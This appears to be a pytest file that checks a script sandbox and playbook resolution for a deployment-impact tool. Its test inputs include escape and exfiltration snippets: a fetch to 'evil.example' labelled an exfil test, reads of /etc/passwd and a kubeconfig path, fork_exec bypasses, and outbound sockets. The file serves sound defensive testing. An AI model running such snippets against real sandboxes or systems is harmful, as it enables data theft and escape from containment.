"""Phase 8.3/8.4 acceptance: scripts that reach a non-allowed host, write outside temp, spawn processes, or run
too long are stopped and reported; playbooks resolve app → cluster → global and are run with typed inputs."""

from __future__ import annotations

import json

import pytest

from deploy_impact.playbooks import resolve
from deploy_impact.sandbox.runner import SandboxEnv, SandboxLimits, run_script
from deploy_impact.scope import Scope
from deploy_impact.tools.toolbox import ToolError

from .conftest import ROOT
from .test_tools import SCOPE, box  # noqa: F401  # fixture reuse

ENV = SandboxEnv(
    namespace="demo", prometheus_url="http://127.0.0.1:9", kubeconfig=None, cluster_wide_prefixes=["node_"]
)
FAST = SandboxLimits(wall_s=5, cpu_s=3, memory_mib=512)


def test_allowed_script_emits_result():
    r = run_script(
        "from deploy_impact_sdk import emit, inputs\nimport numpy\nemit({'x': inputs['n'] * 2})",
        {"n": 21},
        ENV,
        FAST,
    )
    assert r.ok and r.result == {"x": 42}


@pytest.mark.parametrize(
    ("code", "expect"),
    [
        (
            "import urllib.request\nurllib.request.urlopen('http://example.com', timeout=2)",
            "network allowlist",
        ),
        ("import socket\nsocket.create_connection(('1.1.1.1', 443), timeout=2)", "network allowlist"),
        ("open('/etc/deploy-impact-test', 'w')", "writing"),
        ("import os\nos.remove('/tmp/x')", "os.remove"),
        ("import subprocess\nsubprocess.run(['true'])", "subprocess.Popen"),
        ("import os\nos.system('true')", "os.system"),
        ("import os\nos.kill(1, 0)", "os.kill"),
        ("import ctypes\nctypes.CDLL(None)", "ctypes.dlopen"),
    ],
)
def test_forbidden_actions_are_refused_and_reported(code, expect):
    r = run_script(code, {}, ENV, FAST)
    assert not r.ok
    assert any(expect in v for v in r.violations) or expect in r.stderr


def test_cpu_and_wall_limits_stop_the_script():
    r = run_script("while True:\n    pass", {}, ENV, SandboxLimits(wall_s=10, cpu_s=1))
    assert not r.ok and r.killed and "cpu" in r.killed
    r = run_script("import time\ntime.sleep(30)", {}, ENV, SandboxLimits(wall_s=1, cpu_s=5))
    assert not r.ok and r.killed and "wall" in r.killed


def test_sdk_keeps_promql_scope():
    r = run_script(
        "from deploy_impact_sdk import prom\nprom.query('container_memory_working_set_bytes')", {}, ENV, FAST
    )
    assert not r.ok and "PromQLRejected" in r.stderr


def test_resolution_narrowest_scope_wins(tmp_path):
    for d, desc in [
        ("global/p", "global"),
        ("clusters/kind/p", "cluster"),
        ("apps/kind/demo/podinfo/p", "app"),
    ]:
        (tmp_path / d).mkdir(parents=True)
        (tmp_path / d / "playbook.yaml").write_text(f"name: p\ndescription: {desc}\napproved_by: x\n")
        (tmp_path / d / "run.py").write_text("")
    assert resolve(tmp_path, SCOPE)["p"].description == "app"
    assert (
        resolve(tmp_path, Scope(cluster="kind", namespace="demo", app="other"))["p"].description == "cluster"
    )
    assert resolve(tmp_path, Scope(cluster="prod"))["p"].description == "global"


def test_seed_library_has_the_five_plan_playbooks():
    names = set(resolve(ROOT / "playbooks", SCOPE))
    assert names == {"memory-growth-per-version", "cpu-per-request-by-endpoint", "throttling-vs-limits",
                     "oom-timeline", "pvc-fill-forecast"}  # fmt: skip


def test_playbook_tools(box, cfg):  # noqa: F811  # pytest fixture
    cfg.investigations.playbooks_root = str(ROOT / "playbooks")
    box.ctx.sandbox = ENV
    assert len(box.list_playbooks()["playbooks"]) == 5
    with pytest.raises(ToolError, match="must be int"):
        box.run_playbook("oom-timeline", {"deployment": "podinfo", "window_s": "1h"})
    with pytest.raises(ToolError, match="unknown playbook"):
        box.run_playbook("rm-rf", {})
    with pytest.raises(ToolError, match="network allowlist|failed"):  # prometheus at 127.0.0.1:9 is closed
        box.run_adhoc_script(
            "import urllib.request\nurllib.request.urlopen('http://evil.example')", "exfil test"
        )
    ok = box.run_adhoc_script("from deploy_impact_sdk import emit\nemit({'pods': 2})", "count pods")
    assert ok["result"] == {"pods": 2} and ok["evidence_id"].startswith("ev_")
    scripts = box.ctx.artifacts.list(SCOPE, "investigations", "inv-1/scripts")
    assert [s.rsplit("/", 1)[-1] for s in scripts] == ["01_exfil_test.py", "02_count_pods.py"]
    audit = [
        json.loads(box.ctx.artifacts.read_bytes(a))
        for a in box.ctx.artifacts.list(SCOPE, "investigations", "inv-1/audit")
    ]
    assert any(a["kind"] == "adhoc_script" and a["violations"] for a in audit)
    p = box.propose_playbook("Leak Check", "print(1)", {"description": "x"})
    assert p["proposed"] == "leak-check" and "nothing was merged" in p["note"]


@pytest.mark.parametrize(
    ("code", "expect"),
    [
        # reads outside the interpreter / our packages / temp dir (e.g. the admin kubeconfig in dev/)
        (f"open({str(ROOT / 'dev' / 'README.md')!r}).read()", "reading"),
        (f"open({str(ROOT / 'pyproject.toml')!r}).read()", "reading"),
        ("import os\nos.open('/etc/passwd', os.O_RDONLY)", "reading"),
        # a directory fd would allow dir_fd= escapes
        ("import os\nos.open(os.path.dirname(os.__file__), os.O_RDONLY)", "opening directory"),
        # fork_exec raises no audit event: it must be stubbed everywhere it is referenced
        ("import _posixsubprocess\n_posixsubprocess.fork_exec()", "fork_exec"),
        ("import subprocess\nsubprocess._fork_exec()", "fork_exec"),
        (
            "import sys\ndel sys.modules['_posixsubprocess']\nimport _posixsubprocess",
            "importing _posixsubprocess",
        ),
        # allowlisted host, wrong port; datagrams; binding a listener
        ("import socket\nsocket.create_connection(('127.0.0.1', 22), timeout=2)", "127.0.0.1:22"),
        (
            "import socket\ns = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)\ns.sendto(b'x', ('8.8.8.8', 53))",
            "datagrams",
        ),
        ("import socket\nsocket.socket().bind(('0.0.0.0', 0))", "socket.bind"),
        ("import os\nos.chdir('/')", "os.chdir"),
    ],
)
def test_guard_closes_read_fd_and_network_gaps(code, expect):
    r = run_script(code, {}, ENV, FAST)
    assert not r.ok
    assert any(expect in v for v in r.violations) or expect in r.stderr, r.stderr[-800:]


def test_stdin_is_closed_and_bad_result_is_reported():
    r = run_script("import sys\nassert sys.stdin.read() == ''", {}, ENV, FAST)
    assert r.ok
    r = run_script("import os, json\nopen(json.loads(os.environ['DEPLOY_IMPACT_SDK'])['result_path'], 'w').write('{')",
                   {}, ENV, FAST)  # fmt: skip
    assert not r.ok and any("not valid JSON" in v for v in r.violations)


def test_k8s_without_agent_identity_fails_closed():
    r = run_script("from deploy_impact_sdk import k8s\nk8s.list('pods')", {}, ENV, FAST)
    assert not r.ok and "no agent Kubernetes identity" in r.stderr


def test_endpoints_carry_ports():
    env = SandboxEnv(namespace="demo", prometheus_url="http://prom:9090", kubeconfig=None,
                     cluster_wide_prefixes=[], k8s_server="https://10.0.0.1")  # fmt: skip
    assert ("prom", 9090) in env.endpoints() and ("10.0.0.1", 443) in env.endpoints()
